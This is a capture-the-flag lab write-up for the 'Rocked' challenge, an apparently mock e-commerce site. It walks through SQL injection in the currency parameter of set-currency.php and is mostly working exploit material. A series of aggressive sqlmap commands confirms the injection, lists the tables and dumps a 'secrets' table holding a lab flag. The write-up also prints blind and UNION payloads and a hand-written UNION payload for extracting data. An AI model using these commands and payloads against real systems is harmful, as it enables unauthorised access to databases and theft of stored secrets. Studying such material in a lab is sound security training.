# Rocked

### Lab Link

[Rocked — WebVerse Pro](https://dashboard.webverselabs-pro.com/events/rocked)

---

### Skills & Knowledge

- SQL Injection (Boolean-based blind, Time-based blind, UNION-based)
- Automated Exploitation with `sqlmap`
- Database Enumeration (SQLite)
- Business-logic recon on an e-commerce flow (cart, checkout, order confirmation)

---

## Vulnerability Overview

### Vulnerability Type: SQL Injection via `c` Parameter leading to Full Database Disclosure

> *Target: Currency-switch endpoint (`/set-currency.php?c=`)*

### Initial Reconnaissance & Restrictions

The target is an e-commerce site ("Rocked — Fine Fretted Instruments") with a standard catalog/cart/checkout flow: `catalog.php?cat=`, `product.php?slug=`, `cart.php`, `checkout.php`, `order.php?ref=`.

The site exposes a currency switcher (`set-currency.php?c=GBP&return=/`) used to change the displayed currency on every page. The `c` parameter looked like a candidate for a backend lookup (currency symbol/rate), and `checkout.php` was confirmed to carry no price/product data client-side (only customer and payment fields), ruling out client-side price tampering and refocusing attention on `set-currency.php`.

### Exploitation

- #### Step 1 — Confirm Injection

  ```
  sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/set-currency.php?c=GBP&return=%2F" \
    --batch --random-agent --level=5 --risk=3 --dbms=sqlite \
    --flush-session --text-only
  ```

  **Result:** parameter `c` (GET) confirmed injectable via three techniques:

  ```
  Parameter: c (GET)
      Type: boolean-based blind
      Title: AND boolean-based blind - WHERE or HAVING clause
      Payload: c=GBP' AND 1083=1083-- NiNO&return=/
  
      Type: time-based blind
      Title: SQLite > 2.0 AND time-based blind (heavy query)
      Payload: c=GBP' AND 9464=LIKE(CHAR(65,66,67,68,69,70,71),UPPER(HEX(RANDOMBLOB(500000000/2))))-- VOfH&return=/
  
      Type: UNION query
      Title: Generic UNION query (NULL) - 5 columns
      Payload: c=-7169' UNION ALL SELECT NULL,NULL,CHAR(...)||CHAR(...)||CHAR(...),'kVqNlvfPUbVRBIvuousQ',NULL-- Fnhh&return=/
  ```

  Back-end confirmed as **SQLite**, front-end as **PHP**.
- #### Step 2 — Enumerate Tables

  ```
  sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/set-currency.php?c=GBP&return=%2F" \
    --batch --random-agent --level=5 --risk=3 --dbms=sqlite \
    --text-only --tables
  ```

  **Result:**

  ```
  [6 tables]
  +-----------------+
  | brands          |
  | currencies      |
  | orders          |
  | products        |
  | secrets         |
  | sqlite_sequence |
  +-----------------+
  ```
- #### Step 3 — Enumerate Columns

  ```
  sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/set-currency.php?c=GBP&return=%2F" \
    --batch --random-agent --level=5 --risk=3 --dbms=sqlite \
    --text-only -T "secrets" --columns
  ```

  **Result:**

  ```
  Table: secrets
  [2 columns]
  +--------+------+
  | Column | Type |
  +--------+------+
  | name   | TEXT |
  | value  | TEXT |
  +--------+------+
  ```
- #### Step 4 — Dump Sensitive Table

  ```
  sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/set-currency.php?c=GBP&return=%2F" \
    --batch --random-agent --level=5 --risk=3 --dbms=sqlite \
    --text-only -T "secrets" -C "name,value" --dump
  ```

  **Result:**

  ```
  Table: secrets
  [1 entry]
  +-------------------+--------------------------------------------+
  | name              | value                                      |
  +-------------------+--------------------------------------------+
  | warehouse_api_key | WEBVERSE{7960a769935dc98b9cf93273a71b3582} |
  +-------------------+--------------------------------------------+
  ```

## Proof of Concept

### Steps to Reproduce

1. Identify the vulnerable parameter: `c` on the `/set-currency.php` endpoint.
2. Confirm injectability:

   ```
   sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/set-currency.php?c=GBP&return=%2F" --batch --random-agent --level=5 --risk=3 --dbms=sqlite --flush-session --text-only
   ```
3. Enumerate tables in the (single-file) SQLite database:

   ```
   sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/set-currency.php?c=GBP&return=%2F" --batch --random-agent --level=5 --risk=3 --dbms=sqlite --text-only --tables
   ```
4. Enumerate the columns of the `secrets` table:

   ```
   sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/set-currency.php?c=GBP&return=%2F" --batch --random-agent --level=5 --risk=3 --dbms=sqlite --text-only -T "secrets" --columns
   ```
5. Dump the `name`/`value` columns from `secrets` to extract the flag:

   ```
   sqlmap -u "https://UNIQUE-URL.events.webverselabs-pro.com/set-currency.php?c=GBP&return=%2F" --batch --random-agent --level=5 --risk=3 --dbms=sqlite --text-only -T "secrets" -C "name,value" --dump
   ```
6. Confirm successful extraction by locating the flag string in the `secrets` table output:

   ```
   warehouse_api_key = WEBVERSE{......}
   ```

### Manual (non-sqlmap) PoC payload

```
c=-7169' UNION ALL SELECT NULL,NULL,name,value,NULL FROM secrets-- -&return=/
```

Sent as the `c` parameter on `GET /set-currency.php`, this reflects directly into columns 3 and 4 of the page (the two columns confirmed reflective during UNION-column fuzzing).
